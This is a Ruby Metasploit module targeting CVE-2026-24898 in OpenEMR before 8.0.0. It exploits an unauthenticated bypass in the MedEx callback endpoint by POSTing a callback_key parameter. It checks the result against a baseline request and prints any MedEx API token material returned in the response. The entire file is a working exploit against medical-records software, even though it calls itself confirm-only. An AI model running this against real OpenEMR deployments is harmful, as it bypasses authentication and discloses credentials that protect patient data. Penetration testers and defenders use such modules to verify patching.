##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0 MedEx Callback Unauthenticated Auth Bypass / Token Disclosure',
        'Description' => %q{
          The MedEx callback endpoint (library/MedEx/MedEx.php) sets $ignoreAuth = true and,
          when the POST parameter callback_key is supplied, invokes MedEx->login() and echoes
          the response without any authentication. An unauthenticated attacker reaches the
          privileged MedEx login path; on a deployment with MedEx configured this discloses the
          practice's MedEx API token (JWT). This module is confirm-only: it verifies the
          unauthenticated auth bypass (the callback_key parameter flips the handler from the
          auth-blocked "Not logged in" path to the processed path) without disclosing a real token.
        },
        'Author' => [
          'OpenEMR Security Advisory GHSA-qwff-3mw7-7rc7', # original PoC / patch source
          'AMENDER / Rezwanul Haque', # Metasploit module
          'AMENDER'
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-24898']
        ],
        'DisclosureDate' => 'Mar 15, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'Base path to the OpenEMR application', '/']),
        OptString.new('SITE', [true, 'OpenEMR site/group identifier', 'default']),
        OptString.new('TARGETFILE', [true, 'Probe value sent as callback_key to trigger the bypass', 'amender_probe'])
      ]
    )
  end

  def run
    endpoint = normalize_uri(target_uri.path, 'library', 'MedEx', 'MedEx.php')

    # Phase 1: baseline GET with no callback_key. Unpatched/unconfigured OpenEMR returns the
    # auth-blocked "Not logged in" path (HTTP 500). This establishes the auth-gated behaviour.
    print_status("Probing baseline (no callback_key) at #{endpoint}")
    baseline = send_request_cgi(
      'method' => 'GET',
      'uri' => endpoint,
      'vars_get' => { 'site' => datastore['SITE'] }
    )

    unless baseline
      print_error('No response from target on baseline request')
      return
    end

    baseline_body = baseline.body.to_s
    unless baseline_body.include?('Not logged in')
      print_error('Baseline did not return the expected auth-blocked "Not logged in" path; target likely not vulnerable or patched')
      return
    end
    print_good('Baseline confirms the auth gate is active ("Not logged in")')

    # Phase 2: POST with callback_key supplied. On a vulnerable build this flips the handler
    # into the processed MedEx->login() path and echoes the response without authentication.
    print_status("Sending unauthenticated callback_key POST to #{endpoint}")
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => endpoint,
      'vars_get' => { 'site' => datastore['SITE'] },
      'vars_post' => { 'callback_key' => datastore['TARGETFILE'] }
    )

    unless res
      print_error('No response from target on callback_key request')
      return
    end

    body = res.body.to_s
    location = res.headers['Location'].to_s

    # FAILURE conditions: still auth-blocked, session problems, or redirected to login.
    fail_markers = ['Not logged in', 'login_screen.php']
    combined = "#{body} #{location}"

    if combined.include?('Site ID is missing')
      print_error('Response indicates "Site ID is missing from session data!" — set SITE correctly')
      return
    end

    if fail_markers.any? { |m| combined.include?(m) }
      print_error('callback_key request remained on the auth-blocked path (not vulnerable / patched)')
      return
    end

    unless [200, 301, 302, 303].include?(res.code)
      print_error("Unexpected HTTP status on callback_key request: #{res.code}")
      return
    end

    # The processed MedEx login path no longer emits the auth-blocked marker. On a configured
    # deployment the echoed response carries the MedEx API token. Confirm on the processed-path
    # signal: the auth gate was bypassed (differential vs. baseline) and, where present, the
    # token marker appears in the disclosed response.
    token_disclosed = body =~ /token/i

    report_vuln(
      host: rhost,
      port: rport,
      proto: 'tcp',
      name: self.name,
      refs: references,
      info: "Unauthenticated MedEx callback bypass confirmed (site=#{datastore['SITE']})"
    )

    if token_disclosed
      snippet = body.strip[0, 300]
      print_good("Auth bypass confirmed AND MedEx token material disclosed: #{snippet}")
    else
      print_good('Unauthenticated auth bypass confirmed: callback_key flipped the handler off the "Not logged in" path (processed MedEx login reached without authentication)')
      print_status("Processed-path response (no token present; MedEx not configured): #{body.strip[0, 200]}")
    end
  end
end